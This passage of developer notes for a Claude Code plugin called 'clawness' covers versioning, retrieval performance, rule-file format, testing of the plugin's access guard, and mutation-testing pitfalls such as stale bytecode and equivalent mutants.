  on Windows and mangle them into mojibake (`—` → `â€"`) *at load time*. `clawness
  lint` now flags non-UTF-8 / U+FFFD rule files; keep new reads/writes UTF-8.
- **Keep retrieval a couple of ms** — no heavy imports or model loads in
  `claude_hook.py`/`core.py`. It was ~0.8ms at 121 rules, ~1.6ms at 195, and ~3ms at
  212 (after adding the `__ml__` concept group); the concept-expansion pass scales with
  both corpus size and `_CONCEPT_GROUPS`, so measure with `clawness bench` when adding either.
- **Version lives in 4 places** — bump `pyproject.toml`, `.claude-plugin/plugin.json`,
  `.claude-plugin/marketplace.json`, and `clawness/__init__.py` (`__version__`) together,
  and add a CHANGELOG entry. `tests/test_version.py` asserts all four agree + a CHANGELOG
  entry exists, so a drift fails CI.
- Rule YAML: `id, domain, severity, tags, triggers, when, rule, violation, correct`
  (concept terms must be single tokens; multi-word phrases never match).
- **`{{CURRENT_DATE}}`** in any rule field is replaced at render time with the live
  month + year (e.g. "June 2026") — see `_DATE_TOKEN`/`_current_date` in `core.py`.
  Substituted only on render, not in the search text, so retrieval stays
  date-independent. `ENF-CURRENT-001` uses it.
- Two things can't be tested from a sandbox: a real `pip install -e .` completing,
  and plugin hooks on a real Windows + python.org box. Smoke-test both before release.
  The access guard's decline path is now covered two ways so it's no longer a
  load-bearing manual check: `tests/test_access_guard_hook.py` drives the real hook at
  the dispatch level (PreToolUse records `pending`, PostToolUse confirms only WITH a
  `tool_response`), and the confirm additionally requires that execution evidence — so
  even if a build ever fired PostToolUse for a declined call, it wouldn't settle. A
  real-session decline click-test (ask → "no" → retry → must ask again) is still a nice
  final sanity check, but defense-in-depth no longer rests on it.
- **A guard write-test whose project root is a `mkdtemp()` dir proves nothing about the
  root check.** `_classify_write` exempts anything under `tempfile.gettempdir()`
  unconditionally, and `tests/test_guard.py::_project` builds its roots there — so the
  temp clause, not `_within(p, root)`, is what allows those writes. Measured: deleting
  `_within(p, root)` outright left all 88 guard tests green. Any test that means to
  exercise the project-root boundary (or the plan-file exemption, same `or` chain) must
  first point the temp exemption elsewhere — see
  `test_in_project_write_is_allowed_by_the_root_check_not_the_temp_exemption`.
- **Run any mutation/sabotage harness with `PYTHONDONTWRITEBYTECODE=1`.** The usual
  shape is: write a mutant into the real source → run pytest in a subprocess →
  restore. Two same-sized mutations in a row (renaming an env-var string, flipping a
  comparison) can land in one coarse mtime bucket, and CPython's `.pyc` validity check
  is (mtime, source size) — so the second run silently imports the *first* mutant's
  bytecode and the mutation is reported as **surviving**. Four mutants in the 1.6.0
  audit looked uncaught for exactly this reason and were killed on a clean re-run.
  This is a different failure from the false survivors mutmut itself reports (weak
  test selection); both mean the same thing — **apply the mutant by hand and confirm
  green before writing a test for it**.
- **Two mutants in the 1.6.0 audit are equivalent, not gaps. Don't re-chase them.**
  `rank_lessons`' `if top_k <= 0` (a `< 0` variant is unobservable — the downstream
  `[: top_k * 2]` and `[:top_k]` slices empty out at 0 anyway), and
  `tfidf_map.get(i, 0.0)`'s default (BM25 and TF-IDF run over the *same* tokenization
  and both slice to `top_k * 2`, so an index BM25 ranks is never absent from the
  TF-IDF map; the default is unreachable). Both were probed against real corpora
  before being classified.
- **When a source file carries two byte-identical guards, a positional
  `str.replace(old, new, 1)` mutates only the first.** `core.py`'s
  "build_index() must be called" check appears in both `_rank` and `retrieve`; a
  harness that mutates one and tests the other reports a false survivor. Mutate every
  copy, or anchor on surrounding context.
